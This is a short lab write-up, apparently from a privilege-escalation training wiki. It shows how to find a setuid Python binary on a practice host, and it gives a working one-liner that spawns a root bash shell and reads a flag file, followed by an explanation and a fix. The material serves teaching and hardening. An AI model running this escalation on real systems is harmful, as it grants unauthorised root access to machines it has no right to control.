# C01 · Station B — setuid python · ★☆☆☆

> [[Chapter-01-Overview]] · Previous: [[C01-Station-A-GTFOBins-find]] · Next: [[C01-Station-C-PATH-Hijack]]
> Host: `target-suid` · binary: `/usr/local/bin/suid-python`

A setuid interpreter runs your code as root.

## Spot it

```bash
ls -l /usr/local/bin/suid-python
```

`-rwsr-xr-x`, owner root, and it is Python.

## Do it

```bash
/usr/local/bin/suid-python -c 'import os; os.setuid(0); os.system("/bin/bash")'
id
cat /root/flag.txt
```

`setuid(0)` sets the real uid to root as well. Bash then has no lower uid to fall back to, so `-p` is not required here.

## Why

The setuid bit starts Python as root. `-c` is your program. `os.setuid(0)` is allowed because the effective uid is already 0.

## Fix

Do not put the setuid bit on Python, Perl, or any other interpreter. `chmod 755 /usr/local/bin/suid-python`.
